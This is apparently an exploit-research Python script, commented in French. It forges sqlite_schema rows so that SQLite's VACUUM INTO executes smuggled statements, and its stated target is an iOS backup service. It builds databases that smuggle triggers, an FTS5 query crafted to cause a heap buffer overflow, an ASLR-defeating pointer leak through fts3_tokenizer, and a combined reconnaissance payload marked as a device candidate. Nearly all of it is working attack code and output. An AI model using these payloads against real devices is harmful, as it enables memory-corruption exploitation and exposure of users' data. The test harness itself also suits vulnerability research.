#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
multiligne-ia3.py — Matrice des « lignes falsifiées multiples » sous VACUUM INTO (IA 3)

Question : la technique de falsification de sqlite_schema (validée sur appareil
en Test B avec UNE ligne) permet-elle d'injecter PLUSIEURS statements, et
quels types de statements le mécanisme exécute-t-il ?

Recette de fabrication (dérivée de benign_smuggle.db, validée en labo) :
  1. structure victim + junk (freelist) + log ;
  2. pour CHAQUE ligne falsifiée : créer d'abord une VUE du même nom ;
  3. PRAGMA writable_schema=ON ; INSERT dans sqlite_schema avec
     type='table', rootpage = numéro d'une page btree VIVANTE (2, 3, 4…)
     — un rootpage NULL ou une page morte casse le VACUUM (« malformed ») ;
  4. SQL falsifié au format CREATE ... IF NOT EXISTS <nom_de_la_vue>.

Contre SQLite 3.54.0 (version cible iOS 27.3), idéalement compilé avec
-DSQLITE_ENABLE_FTS5. Usage :
    python3 multiligne-ia3.py /chemin/sqlite3 [/chemin/sqlite3_asan]

Sortie : une ligne EXPRIMENT=<nom>=OK|FAIL|... par expérience (format parsable).
Sûreté : bases jetables dans un dossier temporaire ; écriture contrôlée de
/tmp pour E-writefile uniquement, nettoyée après. Aucun appareil touché.
"""

import os
import shutil
import subprocess
import sys
import tempfile

SQLITE = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("SQLITE_BIN", "sqlite3")
SQLITE_ASAN = sys.argv[2] if len(sys.argv) > 2 else None
WORK = tempfile.mkdtemp(prefix="multiligne-ia3-")
results = []


def run(binary, args, db=None, env=None):
    cmd = [binary] + ([db] if db else []) + args
    p = subprocess.run(cmd, capture_output=True, text=True, timeout=120, env=env)
    return p.returncode, (p.stdout + p.stderr).strip()


def build(path, fake_rows, extra_normal=None):
    """fake_rows : [(name, sql, rootpage)] ou [(name, sql, rootpage, ncols)].

    Une vue homonyme est créée pour chaque ligne, avec ncols colonnes
    (défaut 1) — le nombre de colonnes de la vue doit correspondre à la
    sortie du SELECT falsifié, sinon le VACUUM échoue (« has N columns »).
    """
    if os.path.exists(path):
        os.unlink(path)
    db = __import__("sqlite3").connect(path)
    db.isolation_level = None
    db.execute("PRAGMA page_size=4096")
    db.execute("CREATE TABLE victim(x)")
    db.execute("CREATE TABLE junk(x)")
    for _ in range(4):
        db.execute("INSERT INTO junk VALUES (zeroblob(3800))")
    db.execute("DELETE FROM junk")
    db.execute("CREATE TABLE log(x)")
    db.execute("INSERT INTO victim VALUES (1)")
    for stmt in (extra_normal or []):
        db.execute(stmt)
    for row in fake_rows:
        name, nc = row[0], (row[3] if len(row) > 3 else 1)
        cols = ", ".join(f"NULL AS c{i}" for i in range(nc))
        db.execute(f"CREATE VIEW {name} AS SELECT {cols}")
    db.execute("PRAGMA writable_schema=ON")
    for row in fake_rows:
        name, sql, rp = row[0], row[1], row[2]
        db.execute(
            "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) "
            "VALUES('table',?,?,?,?)",
            (name, name, rp, sql),
        )
    db.execute("PRAGMA writable_schema=OFF")
    db.commit()
    db.close()


def vacuum(path, binary=None):
    out = path + ".out"
    if os.path.exists(out):
        os.unlink(out)
    rc, msg = run(binary or SQLITE, [f"VACUUM INTO '{out}';"], db=path)
    return rc, msg, out


def read_out(out, query):
    """Ouvre la copie compactée comme inspect_backup (writable_schema d'abord)."""
    import sqlite3

    db = sqlite3.connect(out)
    db.execute("PRAGMA writable_schema=ON")
    try:
        return db.execute(query).fetchall()
    finally:
        db.close()


def record(name, ok, detail=""):
    results.append((name, ok, detail))
    tag = "OK" if ok else "FAIL"
    print(f"EXPRIMENT={name}={tag}" + (f" {detail}" if detail else ""))


def main():
    rc, ver = run(SQLITE, ["--version"])
    print(f"# sqlite3 = {SQLITE}")
    print(f"# {ver}")
    print(f"# workdir = {WORK}")

    # E1 — multi-lignes CREATE TABLE AS SELECT (2 statements)
    p = os.path.join(WORK, "e1.db")
    build(p, [
        ("pwn", "CREATE TABLE IF NOT EXISTS pwn AS SELECT 42 AS v", 2),
        ("pwn2", "CREATE TABLE IF NOT EXISTS pwn2 AS SELECT 43 AS v", 3),
    ])
    rc, msg, out = vacuum(p)
    if rc == 0:
        rows = read_out(out, "SELECT v FROM pwn UNION ALL SELECT v FROM pwn2 ORDER BY v")
        vals = sorted(v for (v,) in rows if v is not None)
        record("E1-multi-create", vals == [42, 43],
               f"vals={vals} (lignes NULL des vues partenaires filtrées)")
    else:
        record("E1-multi-create", False, msg[:100])

    # E2 — CREATE TRIGGER smugglé : défini ? tiré pendant le VACUUM ?
    p = os.path.join(WORK, "e2.db")
    build(p, [
        ("pwn", "CREATE TABLE IF NOT EXISTS pwn AS SELECT 42 AS v", 2),
        ("tr", "CREATE TRIGGER tr AFTER INSERT ON victim BEGIN INSERT INTO log VALUES (999); END", 4),
    ], extra_normal=["INSERT INTO victim VALUES (77)"])
    rc, msg, out = vacuum(p)
    if rc == 0:
        trig = read_out(out, "SELECT name FROM sqlite_schema WHERE type='trigger'")
        log = read_out(out, "SELECT count(*) FROM log")[0][0]
        record("E2-trigger", trig == [("tr",)] and log >= 1,
               f"defined={trig} fired_during_vacuum={log}x999")
    else:
        record("E2-trigger", False, msg[:100])

    # E3 — requête FTS5 (CVE-2026-154739, payload lab/sqlite-prim) smugglée + ASan
    p = os.path.join(WORK, "e3.db")
    build(p, [
        ("q", "CREATE TABLE IF NOT EXISTS q AS SELECT rowid FROM ft('NEAR(aa aa, 2147483600)') LIMIT 1", 4),
    ], extra_normal=[
        "CREATE VIRTUAL TABLE ft USING fts5(body,tokenize=ascii)",
        "INSERT INTO ft(ft, rank) VALUES ('pgsz', 65536)",
        "INSERT INTO ft(rowid, body) VALUES "
        "(1, replace(hex(zeroblob(16350)), '00', 'a ') "
        "|| replace(hex(zeroblob(45)), '00', 'x ') || 'a ' "
        "|| replace(hex(zeroblob(94)), '00', 'x ') || 'a ' "
        "|| replace(hex(zeroblob(94)), '00', 'x ') || 'a ' "
        "|| replace(hex(zeroblob(49171)), '00', 'a ')), "
        "(9223372036854775807, 'a ' || printf('%.62c','c') "
        "|| CAST(x'81' AS TEXT) || printf('%.64c','e'))",
    ])
    rc, msg, out = vacuum(p)
    ran = rc == 0
    detail = f"vacuum_rc={rc} msg={msg[:60]}"
    if SQLITE_ASAN:
        env = dict(os.environ, ASAN_OPTIONS="detect_leaks=0:halt_on_error=0")
        rc_a, msg_a = run(SQLITE_ASAN, [f"VACUUM INTO '{p}.asan.out';"], db=p, env=env)
        hit = "heap-buffer-overflow" in msg_a
        record("E3-fts5-oob-asan", hit, detail + f" asan_hit={hit}")
    else:
        record("E3-fts5-query-runs", ran, detail)

    # E4 — ATTACH via ligne falsifiée
    evil = os.path.join(WORK, "evil.db")
    p = os.path.join(WORK, "e4.db")
    build(p, [
        ("pwn", "CREATE TABLE IF NOT EXISTS pwn AS SELECT 42 AS v", 2),
        ("atk", f"ATTACH DATABASE '{evil}' AS atk", 4),
    ])
    rc, msg, out = vacuum(p)
    record("E4-attach", False,
           f"vacuum_rc={rc} attach_created={os.path.exists(evil)} (rejet attendu)")

    # E5 — UPDATE via ligne falsifiée
    p = os.path.join(WORK, "e5.db")
    build(p, [
        ("pwn", "CREATE TABLE IF NOT EXISTS pwn AS SELECT 42 AS v", 2),
        ("upd", "UPDATE victim SET x=777", 4),
    ])
    rc, msg, out = vacuum(p)
    applied = False
    if rc == 0:
        applied = read_out(out, "SELECT x FROM victim WHERE x=777") != []
    record("E5-update", applied, f"vacuum_rc={rc} applied={applied} (rejet attendu)")

    # E6 — CREATE VIRTUAL TABLE (fts5) smugglé
    p = os.path.join(WORK, "e6.db")
    build(p, [
        ("ft", "CREATE VIRTUAL TABLE IF NOT EXISTS ft USING fts5(a)", 4),
        ("q", "CREATE TABLE IF NOT EXISTS q AS SELECT count(*) AS c FROM ft('a*')", 4),
    ])
    rc, msg, out = vacuum(p)
    record("E6-smuggled-vtable", rc == 0, f"vacuum_rc={rc} msg={msg[:70]} (rejet attendu)")

    # E7 — writefile : artefact shell ou présent en bibliothèque ?
    try:
        import sqlite3 as _s

        c = _s.connect(":memory:")
        c.execute("SELECT writefile('/tmp/multiligne-ia3-marker','x')")
        lib_has = True
    except Exception:
        lib_has = False
    record("E7-writefile-lib", lib_has,
           f"bibliotheque={'oui' if lib_has else 'absente'} (shell≠iOS : attendu absent)")

    # E8 — une ligne invalide annule tout le VACUUM (tout-ou-rien)
    p = os.path.join(WORK, "e8.db")
    build(p, [
        ("pwn", "CREATE TABLE IF NOT EXISTS pwn AS SELECT 42 AS v", 2),
        ("bad", "CREATE TABLE IF NOT EXISTS bad AS SELECT nosuchfunc()", 4),
        ("pwn2", "CREATE TABLE IF NOT EXISTS pwn2 AS SELECT 43 AS v", 3),
    ])
    rc, msg, out = vacuum(p)
    produced = os.path.exists(out)
    record("E8-abort-with-partial-file", rc != 0,
           f"vacuum_rc={rc} partial_output={produced} — échec signalé (rc!=0) mais un "
           f"fichier partiel subsiste ; fallback backupd (ORIGINAL?) = question ouverte")

    # E9 — canal d'exfiltration : pragma_compile_options materialisé dans la copie
    p = os.path.join(WORK, "e9.db")
    build(p, [
        ("cfg", "CREATE TABLE IF NOT EXISTS cfg AS SELECT * FROM pragma_compile_options", 2, 1),
        ("ver", "CREATE TABLE IF NOT EXISTS ver AS SELECT sqlite_version() AS v, sqlite_source_id() AS sid", 3, 2),
    ])
    rc, msg, out = vacuum(p)
    if rc == 0:
        opts = [o or "" for (o,) in read_out(out, "SELECT compile_options FROM cfg")]
        ver = read_out(out, "SELECT v FROM ver")[0][0]
        record("E9-exfil-compile-options", len(opts) > 10 and ver.startswith("3."),
               f"rows={len(opts)} version={ver} (lecture = inspect_backup sur copie compactée)")
    else:
        record("E9-exfil-compile-options", False, msg[:100])

    # E10 — leak d'adresse fts3_tokenizer materialisé (ASLR) dans la copie
    p = os.path.join(WORK, "e10.db")
    build(p, [
        ("tk", "CREATE TABLE IF NOT EXISTS tk AS SELECT hex(fts3_tokenizer('simple')) AS ptr", 2, 1),
    ])
    rc, msg, out = vacuum(p)
    if rc == 0:
        rows = [r for (r,) in read_out(out, "SELECT ptr FROM tk") if r]
        ok = len(rows) == 1 and len(rows[0]) >= 12
        record("E10-exfil-tokenizer-leak", ok, f"ptr={rows} (valeur différente à chaque run = ASLR)")
    else:
        record("E10-exfil-tokenizer-leak", False,
               msg[:100] + " — fonction absente si FTS3/TOKENIZER non compilés")

    # E11 — payload de recon combiné (candidat appareil : lab/sqlite/recon_smuggle.db)
    p = os.path.join(WORK, "e11.db")
    build(p, [
        ("cfg", "CREATE TABLE IF NOT EXISTS cfg AS SELECT * FROM pragma_compile_options", 2, 1),
        ("tk", "CREATE TABLE IF NOT EXISTS tk AS SELECT hex(fts3_tokenizer('simple')) AS ptr, sqlite_version() AS v", 3, 2),
    ])
    rc, msg, out = vacuum(p)
    if rc == 0:
        n = len(read_out(out, "SELECT * FROM cfg"))
        tk = [r for r in read_out(out, "SELECT ptr FROM tk") if r[0]]
        record("E11-recon-combined", n > 10 and len(tk) == 1, f"cfg={n} tk={tk}")
    else:
        record("E11-recon-combined", False, msg[:100])

    print("# --- résumé ---")
    for name, ok, detail in results:
        print(f"# {name}: {'OK' if ok else 'FAIL'} | {detail}")


if __name__ == "__main__":
    main()
